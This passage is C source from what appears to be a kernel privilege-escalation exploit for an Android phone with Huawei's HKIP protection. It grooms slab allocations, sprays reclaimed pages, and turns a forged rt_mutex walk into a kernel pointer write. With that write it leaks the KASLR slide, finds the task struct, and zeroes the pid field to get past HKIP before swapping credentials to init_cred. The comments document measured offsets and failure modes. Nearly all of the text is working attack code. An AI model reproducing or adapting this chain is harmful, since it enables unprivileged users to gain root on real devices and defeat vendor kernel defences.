     *
     * The idea was to cycle put_cpu_partial()'s drain by forcing fresh slabs.
     * Measured (work/logs/noshrink2-r2.log) it does the opposite: the wave's own
     * mm_struct allocations refill the per-cpu chain, so slabs go 9 -> 21 and
     * cpu_slabs 3 -> 15 and then sit there, and -- worse -- a wave allocation
     * can take the very order-3 block we just discarded, which is the page we
     * need to reclaim.  The natural drain from the bulk release is the lever
     * that actually works; see notes/REAL-DEVICE-GOAL.md. */
    drain_waves(GL_DRAIN_WAVES, 432);
#endif

    /* The reliable discard lever on this kernel.
     *
     * __slab_free only discards when the freed slab is already unfrozen and on
     * the node partial list, and unfreeze_partials() only discards if
     * nr_partial >= min_partial.  Both conditions depend on which CPU's frozen
     * chain the slab happens to sit on, which is not controllable from
     * userspace.
     *
     * __kmem_cache_shrink() (mm/slub.c:4336) side-steps both: flush_all() runs
     * __flush_cpu_slab on every CPU (each calls unfreeze_partials), and the
     * node-partial pass then discards every slab with free == page->objects
     * *without* consulting min_partial.  An empty target slab therefore reaches
     * discard_slab() regardless of which CPU froze it. */
#ifdef GL_NO_SHRINK
    /* Device path: /sys/kernel/slab/mm_struct/shrink is mode 0200, so uid 2000
     * cannot use it.  It is not needed: mm/slub.c's put_cpu_partial() drains the
     * per-CPU partial chain once page->pobjects (one per slab that went
     * full -> partial) exceeds s->cpu_partial, and for a 896-byte object that
     * value is 13.  If >=14 whole slabs go empty on one CPU, unfreeze_partials()
     * then discard_slab()s the empty ones without consulting min_partial.
     * Measured unprivileged (work/logs/groom-r2.log): slabs 24 -> 15 after
     * fork/kill of 800 processes pinned to one CPU, no shrink write at all. */
    printf("[reclaim] shrink skipped (GL_NO_SHRINK): relying on the natural\n"
           "[reclaim] put_cpu_partial drain from the bulk fork/exit groom\n");
    fflush(stdout);
#else
    {
        int sfd = open("/sys/kernel/slab/mm_struct/shrink", O_WRONLY | O_CLOEXEC);
        if (sfd >= 0) {
            ssize_t w = write(sfd, "1", 1);
            close(sfd);
            printf("[reclaim] shrink write=%zd\n", w);
            fflush(stdout);
        } else {
            printf("[reclaim] shrink unavailable\n");
            fflush(stdout);
        }
    }
#endif
#ifdef GL_NO_SHRINK
    /* Release the drain wave HERE, i.e. before the spray.
     *
     * Measured (work/logs/noshrink2-r8.log): the wave's 1000+ frees are what
     * actually discards slabs -- the cache went 61 -> 9 -- but it used to
     * happen after the spray, so the freshly freed pages were handed out to
     * whatever else allocated and our setxattr never saw them.  Freeing the
     * wave first puts the discards inside the window the spray then fills. */
    if (dw) {
        for (int i = 0; i < dw_n; i++) {
            if (dw[i] > 0) {
                kill(dw[i], SIGKILL);
                waitpid(dw[i], NULL, 0);
                dw[i] = -1;
            }
        }
#ifndef GL_DEVICE_BUILD
        report_mm_cache("DIAG after wave release (pre-spray)");
#endif
    }
#endif
#ifndef GL_DEVICE_BUILD
    report_mm_cache("DIAG after shrink");
#endif



    /* Deliberately NO diagnostics here.
     *
     * Anything that opens a file allocates a struct file/dentry/inode, and the
     * window between "target slab discarded to buddy" and "our spray allocates"
     * is exactly the window that must stay allocation-free.  A single
     * /proc/slabinfo read here was enough to lose the page: the reference
     * implementation documents the same trap for its tracefs helper
     * (LIO util.c, "NO track_mm_page('drained') here: the call's tracefs open
     * does a zeroed order-3 kmalloc that steals the just-discarded leak page").
     * Counters are sampled after the spray instead. */

    /* The critical window: from here to the first setxattr(), nothing may
     * allocate.  Everything that needs memory (tmpfs mount, the 256 target
     * files, the payload buffer) was prepared before the leaker was released,
     * precisely so that this window contains only the allocations we want. */

    /* No diagnostics here: a first slab-counter read may allocate (QEMU sysfs
     * opens; the device /proc fd is cached and opened earlier), and this is the
     * window that must stay clean.  The slab counters are sampled after the
     * spray instead. */
    int xattr_calls = 0;
    if (g_xattr_armed)
        xattr_calls = xattr_spray(g_xattr_payload, XATTR_MAX_CALLS);
    printf("[reclaim] order3 spray: armed=%d xattr=%d\n",
           g_xattr_armed, xattr_calls);
    fflush(stdout);

    /* Second attempt, in case the block stayed at order 0. */
    int burst_sends = 0;
    const unsigned char *burst_payload = g_xattr_payload ? g_xattr_payload
                                                         : aligned_payload;
    for (; burst_sends < SPRAY_BURST_MAX; burst_sends++)
        if (send_burst(burst_payload) < 0)
            break;

    long dma_after_burst = cache_slabs("dma-kmalloc-4k");
    long mm_after_free = cache_slabs("mm_struct");
    report_mm_cache("after spray");
    /* Decisive discard check.  Measuring right after the tight spray is too
     * early: the AF_UNIX grooms can discard the target slab during the later
     * drain/wave-release phases (unixcapture-r2 shows 60 -> 49 only after the
     * wave release), and aborting there would throw away a good run.  All groom
     * phases are over by now, nothing has been opened since the spray, so this
     * is the honest "did the mm_struct cache lose the target slab" moment.
     * On the device the counters now come from /proc/slabinfo and the guard
     * was already evaluated right after the tight spray. */
    printf("[groom] late slab count: %ld (informational; the verdict was taken "
           "right after the spray)\n", slab_sysfs("slabs"));
    printf("[gl] spray done, entering GhostLock stage\n");
    fflush(stdout);

#endif
#ifdef GL_HOLD_AFTER_SPRAY
    /* Diagnostic window: lets the host read S BEFORE the walk, which is the
     * only way to tell "reclaim missed" from "walk bug".  See
     * work/diag/oracle.gdb. */
    printf("[gdb] HOLD after spray target=%#llx\n",
           (unsigned long long)target_page);
    fflush(stdout);
    sleep(GL_HOLD_AFTER_SPRAY);
#endif

    /* Privileged setup.  These steps stand in for what the device already
     * provides (/dev/ashmem exists) and for the attacker staging a payload in a
     * world-writable directory.  Everything after the uid drop is unprivileged. */
    char ashmem_path[64] = "/dev/ashmem";
    if (gl_make_ashmem_node(ashmem_path, sizeof(ashmem_path)) != 0)
        printf("[gl] mknod %s: %s\n", ashmem_path, strerror(errno));
    if (gl_ksym("ashmem_misc", &g_gl_ashmem_misc) != 0 ||
        gl_ksym("core_pattern", &g_gl_core_pattern) != 0)
        printf("[gl] ashmem_misc/core_pattern lookup failed\n");
    if (gl_ksym("random_table", &g_gl_random_table) != 0)
        printf("[gl] random_table lookup failed\n");
    printf("[gl] random_table=%#llx bootid_slot=%#llx\n",
           (unsigned long long)g_gl_random_table,
           (unsigned long long)(g_gl_random_table + GL_BOOTID_SLOT));
    printf("[gl] ashmem_misc=%#llx core_pattern=%#llx\n",
           (unsigned long long)g_gl_ashmem_misc,
           (unsigned long long)g_gl_core_pattern);

    {
        int in = open("/exploit", O_RDONLY), out = -1;
        if (in >= 0) {
            out = open("/tmp/h", O_WRONLY | O_CREAT | O_TRUNC, 0755);
            if (out >= 0) {
                char b[65536];
                ssize_t n;
                while ((n = read(in, b, sizeof(b))) > 0) {
                    if (write(out, b, (size_t)n) != n)
                        break;
                }
                close(out);
                chmod("/tmp/h", 0755);
            }
            close(in);
        }
        printf("[gl] helper staged: %s\n", access("/tmp/h", X_OK) == 0 ? "ok" : "FAILED");
    }

    /* The carrier only ever WRITES to this node, and on the device it is
     * crw-rw--w- root:log -- the shell user is in group log, so it may write
     * but not read.  open(O_RDWR) would be refused with EACCES there, so try
     * write-only first and fall back to read-write for the QEMU harness. */
    int hwfd = open("/dev/hwlog_exception", O_WRONLY);
    if (hwfd < 0)
        hwfd = open("/dev/hwlog_exception", O_RDWR);
    printf("[gl] hwlog fd=%d errno=%d\n", hwfd, errno);
    fflush(stdout);

#ifdef GL_S2_INTEGRATION
    /* Fork the S2 groom child while we are still root: its groom reads
     * root-only slab geometry, and it must not race the S1 groom above, so it
     * waits on a pipe until the slide is captured. */
    if (!g_s2_mode && s2_spawn() != 0)
        printf("[s2] spawn failed errno=%d (S2 will be unavailable)\n", errno);
    fflush(stdout);
#endif
    /* From here on we are the attacker: uid 2000, no capabilities.  The --s2
     * child keeps root because only the groom runs there, never the attack. */
    if (!g_s2_mode &&
        (setresgid(2000, 2000, 2000) != 0 ||
         setresuid(2000, 2000, 2000) != 0))
        printf("[gl] uid drop failed: %s\n", strerror(errno));
    printf("[gl] now uid=%d euid=%d\n", (int)getuid(), (int)geteuid());
    fflush(stdout);
#ifdef GL_R9_SUPERVISOR
    /* commit_creds() clears pdeath_signal when uid/gid/caps change (QEMU
     * root->2000; device launch from adb shell is already 2000 so normally
     * untouched).  Re-arm it and re-check the supervisor is still our parent
     * so a dead supervisor can never leave an orphan attempt.  Still before
     * the probe gl_write, so a clean _exit here is pre-walk safe. */
    if (g_r9_enabled) {
        if (prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0) != 0)
            printf("[r9] WARN: PDEATHSIG re-arm failed errno=%d\n", errno);
        if (getppid() != g_r9_sup_pid) {
            printf("[r9] WARN: supervisor gone after cred change -> exit\n");
            fflush(stdout);
            _exit(GL_R9_SETPGID_FAIL_EXIT);
        }
    }
#endif

    gl_dump_bootid("before");

    int wok = -1;

#ifdef GL_CHAIN_PROBE
    /* Constant-free proof that the device chain works.
     *
     * The leaked live child's mm_struct is a heap address we already know, and
     * mm_struct.start_stack (+0x120 in this build) is printed as field 28 of
     * /proc/<pid>/stat in decimal.  So one pointer write of a value we know
     * (the reclaimed page S) into that field, followed by reading the stat
     * file back, is an end-to-end test of groom + carrier + write primitive
     * that needs NO static symbol and no build constant.
     *
     * The only side effect is that child's start_stack. */
    /* Refuse to walk a fake lock on a page we never got: the discard guard
     * fired, so the "reclaimed" page does not belong to us and the walk would
     * read a NULL/garbage rt_mutex and panic.  Run this check before the
     * hwfd/pid gate so "guard=0 never walks" does not depend on a second gate.
     * Clean exit, no oops. */
    if (!g_reclaim_ok) {
        printf("[groom] ABORT-NO-DISCARD: target slab was not shown discarded "
               "(guard=0); skipping the walk instead of panicking "
               "(work/diag/GUARD-DISCARD.md)\n");
        fflush(stdout);
        r9_retry_exit(3);
    }
    if (g_gl_mm_b && hwfd >= 0) {
        char sp[64];
        int sf;
        long unsigned before = 0, after = 0;

        snprintf(sp, sizeof(sp), "/proc/%d/stat", g_gl_pid_b);
        sf = open(sp, O_RDONLY | O_CLOEXEC);
        if (sf < 0)
            printf("[probe] open %s failed errno=%d\n", sp, errno);
        else
            printf("[probe] opened %s\n", sp);
        if (sf >= 0) {
            char sb[1024];
            ssize_t sn = read(sf, sb, sizeof(sb) - 1);
            close(sf);
            if (sn > 0) {
                sb[sn] = 0;
                printf("[probe] stat(%d) bytes=%zd tail: %.200s\n",
                       g_gl_pid_b, sn, sb);
                char *p2 = strrchr(sb, ')');
                int field = 3;
                if (p2) {
                    char *tok = strtok(p2 + 1, " ");
                    while (tok && field < 23) {
                        tok = strtok(NULL, " ");
                        field++;
                    }
                    if (tok)
                        before = strtoul(tok, NULL, 10);
                    else
                        printf("[probe] field 26 missing; stat tail: %.120s\n",
                               p2);
                }
            }
        }
        if (!before)
            printf("[probe] start_code readback got 0 (pid %d alive? %d)\n",
                   g_gl_pid_b, kill(g_gl_pid_b, 0) == 0);
        printf("[probe] mm_b=%#llx S=%#llx start_stack(before)=%#lx\n",
               (unsigned long long)g_gl_mm_b,
               (unsigned long long)target_page, before);
        fflush(stdout);

        /* start_code (mm+0xF0) rather than start_stack: on the QEMU guest the
         * forked child's start_stack comes out 0, while start_code is always a
         * real address for an exec'd image, and /proc/<pid>/stat prints it as
         * field 26. */
        /* total_vm (mm+0xB8): /proc/<pid>/stat prints it as field 23 (vsize =
         * total_vm << PAGE_SHIFT), and it is a large nonzero number for any
         * process, unlike start_code/start_stack/arg_start which the guest's
         * forked child reports as 0 or 1 (see the stat dump in
         * work/logs/gl-probeq-r5.log).  Writing a kernel pointer there makes
         * vsize an unmistakable value. */
        wok = gl_write(s1_pair(GL_PAIR_PROBE), g_gl_page.task,
                       g_gl_mm_b + GL_OFF_MM_TOTAL_VM, target_page,
                       hwfd, 1);
        printf("[probe] write rc=%d\n", wok);
        fflush(stdout);
#if defined(GL_TEST_PRE_CARRIER_ABORT) || defined(GL_TEST_RT_PREEMPT)
        if (wok != 0) {
#if defined(GL_TEST_RT_PREEMPT)
            /* Do NOT _exit()/kill the threads here: W carries a forged stale
             * waiter and exit_group's futex_exit_release can deadlock in this
             * QEMU kernel.  Park main; the host QEMU runner stops on the
             * TEST DONE marker (QEMU-only target). */
            printf("[gl] RT-PREEMPT TEST DONE rc=%d\n", wok);
            fflush(stdout);
            for (;;)
                pause();
#else
            printf("[gl] PRE-CARRIER-ABORT TEST DONE rc=%d\n", wok);
            fflush(stdout);
            _exit(0);
#endif
        }
#endif
#ifdef GL_CAPTURE_OWNER
        {
#ifdef GL_CAPTURE_XATTR
            /* xattr medium: read the page back with getxattr and look for the
             * &rt_sched_class the walk writes into FT+0x150. */
            capture_xattr_diff(g_xattr_payload, XATTR_PAYLOAD);
#else
            /* AF_UNIX readback: the reclaimed page is the skb data area of one
             * of the 4096 datagrams, not necessarily the head of its socket's
             * queue, so scan the queues -- peek, consume only untouched
             * datagrams, and stop with the touched one still queued so the page
             * survives for the credential chain's five further writes.  No
             * recv()/close() on these sockets after this point. */
#ifdef GL_R6_CAPTURE_PREP
#ifdef GL_R7_TPL_CAPTURE
            capture_r6_dgram_peek(r6_cap[1], r6_cap_payload,
                                  r6_peek_buf, GL_R6_DRAIN_LEN,
                                  g_r7_tpl_msgs);
#else
            capture_r6_stream_peek(r6_cap[1], r6_cap_payload,
                                   r6_peek_buf, GL_R6_CAP_LEN);
#endif
#else
#ifdef GL_FORCE_UNIX_SPRAY
            /* the AF_UNIX datagrams are SPRAY_BYTES (32448), not the xattr
             * payload size: passing the wrong length here makes every peek look
             * "short" and silently skips the whole spray -- the same class of
             * measurement bug that produced the earlier "MSG_PEEK cannot read
             * kernel writes" conclusion. */
            capture_unix_drain(g_xattr_payload, SPRAY_BYTES);
#else
            capture_unix_drain(g_xattr_payload, XATTR_PAYLOAD);
#endif
#endif
#endif
            fflush(stdout);
        }
#endif

        sf = open(sp, O_RDONLY | O_CLOEXEC);
        if (sf >= 0) {
            char sb[1024];
            ssize_t sn = read(sf, sb, sizeof(sb) - 1);
            close(sf);
            if (sn > 0) {
                sb[sn] = 0;
                char *p2 = strrchr(sb, ')');
                int field = 3;
                if (p2) {
                    char *tok = strtok(p2 + 1, " ");
                    while (tok && field < 23) {
                        tok = strtok(NULL, " ");
                        field++;
                    }
                    if (tok)
                        after = strtoul(tok, NULL, 10);
                }
            }
        }
        printf("[probe] vsize(after)=%#lx expect=%#lx  %s\n", after,
               (unsigned long)(target_page << 12),
               after == ((unsigned long long)target_page << 12)
                   ? "WRITE-LANDED" : "no-change");
        fflush(stdout);
    }
#endif

#if defined(GL_NO_KALLSYMS) && defined(GL_CHAIN_PROBE)
    /* Zero-symbol build: the capture above is the *only* source of kernel
     * addresses.  slide = leaked &rt_sched_class - link-time rt_sched_class,
     * and everything else is link-time + slide.  Nothing on this path opens
     * /proc/kallsyms, /syms.txt or any other symbol source (gl_ksym() returns
     * -1 immediately when GL_NO_KALLSYMS is defined). */
    if (g_cap_slide && (g_cap_slide & 0x1fffffull) == 0) {
        g_gl_random_table = GL_LINK_RANDOM_TABLE + g_cap_slide;
        g_gl_init_cred    = GL_LINK_INIT_CRED + g_cap_slide;
        g_gl_zero         = GL_LINK_EMPTY_ZERO_PAGE + g_cap_slide;
        printf("[gl] SLIDE-CHAIN slide=%#llx => random_table=%#llx "
               "init_cred=%#llx empty_zero_page=%#llx hkip_uid=%#llx "
               "hkip_gid=%#llx\n",
               (unsigned long long)g_cap_slide,
               (unsigned long long)g_gl_random_table,
               (unsigned long long)g_gl_init_cred,
               (unsigned long long)g_gl_zero,
               (unsigned long long)(GL_LINK_HKIP_UID_ROOT_BITS + g_cap_slide),
               (unsigned long long)(GL_LINK_HKIP_GID_ROOT_BITS + g_cap_slide));
        printf("[gl] SYMBOL-SOURCE: none (GL_NO_KALLSYMS build; all addresses "
               "above = link-time System.map value + captured slide)\n");
        fflush(stdout);
    } else {
        /* C3 fail-closed: the sentinel PRV = S+0x1800 is itself a canonical
         * pointer, so a failed capture used to leave g_cap_slide non-zero and
         * the chain derived wrong addresses.  Only an aligned slide that
         * differs from the sentinel (checked in the capture functions) is
         * accepted here; anything else parks before any further write. */
        g_gl_random_table = 0;
        g_gl_init_cred = 0;
        g_gl_zero = 0;
        printf("[gl] SLIDE-CHAIN: no valid 2MB-aligned captured slide "
               "(slide=%#llx) -- refusing the chain and parking BEFORE any "
               "write1/oracle\n", (unsigned long long)g_cap_slide);
        fflush(stdout);
        for (;;)
            pause();
    }
#endif

#ifdef GL_S2_INTEGRATION
    /* Task 1/2: obtain S2 from a child groom and arm the byte-write backend.
     * Without S2 the pid=0 HKIP bypass cannot be attempted; fail closed. */
    if (s2_verify_and_arm(hwfd) != 0) {
        /* C3: fail CLOSED -- park.  Nothing has been written to random_table yet
         * (write1 comes later), so no cleanup is needed, but returning would
         * let main exit and kill the parked child (and its mm). */
        printf("[s2] S2 unavailable: refusing the pid=0/credential chain and "
               "parking (fail closed)\n");
        fflush(stdout);
        for (;;)
            pause();
    } else {
#ifdef GL_S2_VERIFY_ONLY
        /* Prove the S1 payload still works after the child groom: overwrite the
         * live child's mm->total_vm and read it back through /proc/<pid>/stat
         * (field 23, vsize).  The value is 512 GiB in pages, so it cannot be
         * confused with the real footprint. */
        /* The rb_erase primitive stores `value` AND dereferences
         * value & ~3 as __rb_parent_color, so the value must be a mapped
         * kernel pointer.  0x20000000 is not: measured panic in s2v-r18
         * (PC=rb_erase_cached+0xcc, x0=0x20000000, fault@0x20000010).
         * empty_zero_page is mapped and already used as the collateral target
         * by the hkip bitmap path, so it is safe here. */
        uint64_t tv = g_gl_zero;
        int rc = -1;
        if (!tv) {
            printf("[s2] S2-intact: no empty_zero_page address yet, skipping\n");
        } else {
            rc = gl_write(s1_pair(GL_PAIR_S2_PROBE), g_gl_page.task,
                          g_gl_mm_b + GL_OFF_MM_TOTAL_VM, tv, hwfd, 1);
        }
        printf("[s2] S1-intact write mm->total_vm rc=%d (want %#llx)\n", rc,
               (unsigned long long)(tv << 12));
        fflush(stdout);
        if (g_gl_pid_b > 0) {
            char path[64], sb[2048];
            snprintf(path, sizeof(path), "/proc/%d/stat", g_gl_pid_b);
            int f = open(path, O_RDONLY | O_CLOEXEC);
            if (f >= 0) {
                ssize_t n = read(f, sb, sizeof(sb) - 1);
                close(f);
                if (n > 0) {
                    sb[n] = 0;
                    char *tok[64];
                    int nt = 0;
                    char *p2 = sb;
                    while (nt < 64) {
                        while (*p2 == ' ')
                            p2++;
                        if (!*p2)
                            break;
                        tok[nt++] = p2;
                        while (*p2 && *p2 != ' ')
                            p2++;
                        if (*p2)
                            *p2++ = 0;
                    }
                    if (nt > 22) {
                        printf("[s2] S1-INTACT readback vsize=%s want=%#llx %s\n",
                               tok[22], (unsigned long long)(tv << 12),
                               strtoull(tok[22], NULL, 10) == (tv << 12)
                                   ? "MATCH" : "MISMATCH");
                        fflush(stdout);
                    }
                }
            }
        }
#endif
    }
#ifdef GL_S2_VERIFY_ONLY
    printf("[s2] S2-VERIFY-ONLY: parking after the S2/S1 checks\n");
    fflush(stdout);
    for (;;)
        pause();
#endif
#endif

#ifdef GL_CHAIN_CRED
    /* Three pointer writes, no function pointer anywhere and, apart from
     * random_table, no static data symbol:
     *   1. point the boot_id sysctl's data pointer at mm->owner, then read
     *      /proc/sys/kernel/random/boot_id to learn task;
     *   2+3. point task->real_cred and task->cred at init_cred.
     * Each write uses its own (fake lock, fake top waiter) pair, because the
     * walk dequeues the waiter and clears its rb node. */
    /* Use the live child B that was leaked BEFORE the groom (g_gl_mm_b) and
     * kept parked and alive.  The mm reclaimed by the groom belongs to the
     * target leaker A that the groom had to kill, so A's mm->owner is a dead
     * task_struct; B's mm->owner is the valid task whose creds we redirect. */
    uint64_t mm_b = g_gl_mm_b;

    /* C5 (review): a second successful swap in the same boot would
     * put_cred(init_cred) down to zero and free a static object, so the binary
     * itself refuses a second attempt (reboot() cannot be relied on: as uid
     * 2000 it fails with EPERM). */
    {
        static const char *mk_paths[] = {
            "/data/local/tmp/.gl-boot-once", "/tmp/.gl-boot-once"
        };
        int made = -1, refused = 0;
        for (unsigned i = 0; i < sizeof(mk_paths) / sizeof(mk_paths[0]); i++) {
            int mf = open(mk_paths[i], O_CREAT | O_EXCL | O_WRONLY, 0600);
            if (mf >= 0) {
                (void)!write(mf, "1", 1);
                close(mf);
                made = (int)i;
                break;
            }
            if (errno == EEXIST)
                refused = 1;
        }
        if (refused) {
            printf("[gl] REFUSE: a credential swap was already attempted in "
                   "this boot (marker exists)\n");
            fflush(stdout);
            for (;;)
                pause();
        }
        if (made < 0)
            printf("[gl] WARNING: could not create the boot-once marker; a "
                   "second run in this boot is not prevented\n");
        fflush(stdout);
    }

    if (mm_b && hwfd >= 0 && g_gl_random_table && g_gl_init_cred) {
        /* H2: proc_do_uuid() calls generate_random_uuid(uuid) when
         * uuid[8] == 0 (drivers/char/random.c:2145-2146).  Both boot_id
         * reads below (write1 and the HKIP oracle) put the same target
         * address (random_table[5].data's value) into the byte 8 slot via
         * the rb_erase collateral store, so uuid[8] is the low byte of that
         * target.  If it were zero, reading boot_id would write 16 random
         * bytes over mm->owner (write1) or task->pid/tgid (oracle).  Refuse
         * before write1; current QEMU/device link addresses are 0xb8/0x68. */
        if (((g_gl_random_table + GL_BOOTID_SLOT) & 0xffu) == 0) {
            printf("[gl] REFUSE: boot_id slot target %#llx has low byte 0 "
                   "(uuid[8]==0 -> proc_do_uuid would overwrite mm->owner/"
                   "pid with a random UUID); parking before write1\n",
                   (unsigned long long)(g_gl_random_table + GL_BOOTID_SLOT));
            fflush(stdout);
            for (;;)
                pause();
        }
#ifdef GL_HKIP_PID_ZERO_COLLAT
        /* Harden the live child B BEFORE the first chain write (write1).
         * B re-armed PDEATHSIG after ksnitch's setuid(2000), so if this
         * parent dies before this handshake the kernel kills B; once the
         * handshake succeeds, all later chain failures park instead of
         * exiting (B must never exit with pid==0). */
        if (!g_gl_sh2) {
            printf("[gl] REFUSE: live child shared area missing -> parking "
                   "before write1\n");
            fflush(stdout);
            for (;;)
                pause();
        }
        __atomic_store_n(&g_gl_sh2->harden_req, 1, __ATOMIC_RELEASE);
        {
            uint64_t ht0 = probe_now_ms();
            while (__atomic_load_n(&g_gl_sh2->harden_status,
                                   __ATOMIC_ACQUIRE) == 0 &&
                   probe_now_ms() - ht0 < 30000)
                usleep(5000);
        }
        {
            int hs = __atomic_load_n(&g_gl_sh2->harden_status,
                                     __ATOMIC_ACQUIRE);
            if (hs != 1) {
                printf("[gl] live child hardening failed/timeout "
                       "(harden_status=%d) -> parking before write1\n", hs);
                fflush(stdout);
                for (;;)
                    pause();
            }
        }
        printf("[gl] live child hardened (PDEATHSIG=0, setsid, signals "
               "blocked) before write1\n");
        fflush(stdout);
#endif
        wok = gl_write(s1_pair(GL_PAIR_WRITE1), g_gl_page.task,
                       g_gl_random_table + GL_BOOTID_SLOT,
                       mm_b + GL_OFF_MM_OWNER, hwfd, 1);
        printf("[gl] write1 (read mm->owner) rc=%d\n", wok);
        fflush(stdout);
        uint64_t task = 0;
        /* Print what boot_id now reads, so "the write did not land" and "the
         * value read is not a task pointer" can be told apart. */
        {
            char b[64];
            int bf = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
            if (bf >= 0) {
                ssize_t bn = read(bf, b, sizeof(b) - 1);
                close(bf);
                if (bn > 0) {
                    b[bn] = '\0';
                    printf("[gl] boot_id after write1: %s", b);
                    fflush(stdout);
                }
            }
        }
        if (wok == 0 && bootid_first_qword(&task) == 0 && task >= 0xffff000000000000ull) {
            printf("[gl] mm->owner = %#llx\n", (unsigned long long)task);
            fflush(stdout);
            /* Set our bit in hkip_uid_root_bits instead of clearing pid.
             *
             * Huawei's HKIP runs hkip_check_uid_root() (drivers/hisi/hhee/hkip/
             * critdata.c:57-77) on cred checks: a task whose uids are root gets
             * pr_alert("UID root escalation!") and force_sig(SIGKILL).  The
             * first thing it does is
             *
             *     hkip_get_current_bit(hkip_uid_root_bits, true)
             *
             * and hkip_get_bit() is simply bits[pos/8] >> (pos % 8) (include/
             * linux/hisi/hkip.h).  The array is a page-aligned .bss object that
             * kallsyms lists, so one pointer write can set the bit for this pid.
             *
             * The write primitive stores an 8-byte *pointer value*, so the
             * address is chosen five bytes below our bit: byte 5 of any kernel
             * pointer is 0xff, i.e. bits 40..47 are all set, and our bit lands
             * on one of them.  The collateral store lands in the zero page,
             * which is where the read oracle already writes anyway.
             *
             * Clearing task->pid would be the documented bypass, but a 0 value
             * is unusable here: pc == 0 makes __rb_change_child() write the
             * target into the fake lock's rb_root, and the chain's following
             * rt_mutex_enqueue() then walks that target as an rb node and faults
             * (measured: gl-cred-r31 crashed at address 0x53). */
/*
 * HKIP bypass.  hkip_check_uid_root() first takes a 32-bit field of the task
 * (pid at task+0x5F8 on the device) and, if it is 0, allows the root creds;
 * otherwise it indexes the hkip_*_root_bits pages.  Two ways to satisfy it:
 *
 *  GL_HKIP_BITMAP_WRITES (QEMU rehearsal only)
 *      set our pid's bit in both bitmaps with the rb_erase pointer write.  The
 *      trick is that byte 5 of any kernel pointer is 0xff, i.e. bits 40..47
 *      are set, and the collateral store lands in empty_zero_page.  THIS IS
 *      NOT USABLE ON THE DEVICE: with CONFIG_HHEE=y those pages are registered
 *      read-only + monitored (HKIP_HVC_ROWM_REGISTER) and an EL1 store faults,
 *      which under PANIC_ON_OOPS reboots the phone.
 *
 *  GL_HKIP_PID_ZERO (device)
 *      zero the 4-byte index field so the first check allows us and neither
 *      bitmap is touched.  The rb_erase write primitive stores an 8-byte
 *      *pointer value* at its target, so it cannot produce four zero bytes
 *      there without a 4 GiB-aligned pointer, and even then it would write the
 *      pointer's 0xffffff.. half over the neighbouring tgid slot.  The zero
 *      therefore has to come from a genuine byte-write primitive (the pipe
 *      leak plans's pipe_write merge path, notes/PLAN-VMEMMAP-PIPE-LEAK.md
 *      §3.4).  gl_bytezero() is a weak stub: if no byte-write backend is
 *      linked in it returns -1 and the credential swap below is refused --
 *      fail closed rather than attempt a write that cannot work.
 */
#if defined(GL_HKIP_PID_ZERO_DIRECTMAP) + defined(GL_HKIP_PID_ZERO) + \
    defined(GL_HKIP_PID_ZERO_COLLAT) > 1
#error "define at most one of GL_HKIP_PID_ZERO_COLLAT / GL_HKIP_PID_ZERO / GL_HKIP_PID_ZERO_DIRECTMAP"
#endif
#if defined(GL_HKIP_PID_ZERO_COLLAT)
            /* Leaf-null zero write: one rb_erase collateral store clears
             * 8 bytes at victim_task + GL_TASK_HKIP_INDEX_OFF (pid + tgid).
             * See gl_write_zero8() for the rbtree mechanics.
             *
             * The victim is `task` (mm->owner read through boot_id in
             * write1), NEVER the W thread whose pi_blocked_on triggered the
             * walk.  The boot_id oracle (pair 6) is pointed at the same
             * address before/after so the store is proven, not assumed. */
            int rp = -1, rg = -1;
            {
                uint64_t idx = task + GL_TASK_HKIP_INDEX_OFF;
                _Static_assert((GL_TASK_HKIP_INDEX_OFF & 7u) == 0u,
                               "HKIP pid field must be 8-byte aligned for the "
                               "leaf-null zero8 write");
                if (task < 0xffff000000000000ull || (idx & 7u) != 0) {
                    printf("[gl] HKIP-PID0-COLLAT: bad victim task %#llx / "
                           "idx %#llx -> parking\n",
                           (unsigned long long)task,
                           (unsigned long long)idx);
                    fflush(stdout);
                    gl_park_safe(hwfd, "hkip-bad-task");
                }
                if (!g_gl_random_table ||
                    ((g_gl_random_table + GL_BOOTID_SLOT) & 0xffu) == 0) {
                    printf("[gl] HKIP-PID0-COLLAT: bad oracle target "
                           "(low byte must be non-zero or proc_do_uuid "
                           "generates a UUID) -> parking\n");
                    fflush(stdout);
                    gl_park_safe(hwfd, "hkip-bad-oracle");
                }
#if defined(GL_HKIP_COLLAT_NEG_SKIP_ZERO)
                /* TEST ONLY: prove the QEMU HKIP path really rejects a root
                 * cred with a non-zero pid.  Skip the zero write, keep the
                 * cred swap, let the child's proof gate be killed by HKIP. */
                printf("[gl] HKIP-PID0-COLLAT NEG-SKIP: zero write "
                       "intentionally skipped (pid stays %d) -> cred swap "
                       "follows; expected HKIP kill\n", g_gl_pid_b);
                fflush(stdout);
                rp = rg = 0;
#else
                uint64_t ol = s1_pair(GL_PAIR_ORACLE);
                uint64_t zl = s1_pair(GL_PAIR_HKIP_UID);
                if (!ol || !zl) {
                    printf("[gl] HKIP-PID0-COLLAT: pair allocation failed "
                           "(oracle=%#llx zero=%#llx) -> parking\n",
                           (unsigned long long)ol,
                           (unsigned long long)zl);
                    fflush(stdout);
                    gl_park_safe(hwfd, "pair-reuse");
                }
                char pb[64], pa[64], want[16];
                int prc = gl_write(ol, g_gl_page.task,
                                   g_gl_random_table + GL_BOOTID_SLOT,
                                   idx, hwfd, 1);
                pb[0] = pa[0] = 0;
                {
                    int bf = open("/proc/sys/kernel/random/boot_id",
                                  O_RDONLY | O_CLOEXEC);
                    if (bf >= 0) {
                        ssize_t bn = read(bf, pb, sizeof(pb) - 1);
                        close(bf);
                        if (bn > 0)
                            pb[bn] = 0;
                    }
                }
                snprintf(want, sizeof(want), "%02x%02x%02x%02x",
                         (unsigned)(g_gl_pid_b & 0xff),
                         (unsigned)((g_gl_pid_b >> 8) & 0xff),
                         (unsigned)((g_gl_pid_b >> 16) & 0xff),
                         (unsigned)((g_gl_pid_b >> 24) & 0xff));
                printf("[gl] HKIP-PID0-COLLAT oracle rc=%d BEFORE=%s "
                       "want_prefix=%s\n", prc, pb, want);
                fflush(stdout);
                if (prc != 0 || g_gl_pid_b <= 0 ||
                    strncmp(pb, want, 8) != 0) {
                    printf("[gl] HKIP-PID0-VERIFY: FAIL (BEFORE readback "
                           "mismatch: pid=%d expected prefix %s, got %.8s) "
                           "-> parking\n", g_gl_pid_b, want, pb);
                    fflush(stdout);
                    gl_park_safe(hwfd, "hkip-before-fail");
                }
                rp = gl_write_zero8(zl, g_gl_page.task, idx, hwfd, 1);
                rg = rp;
                {
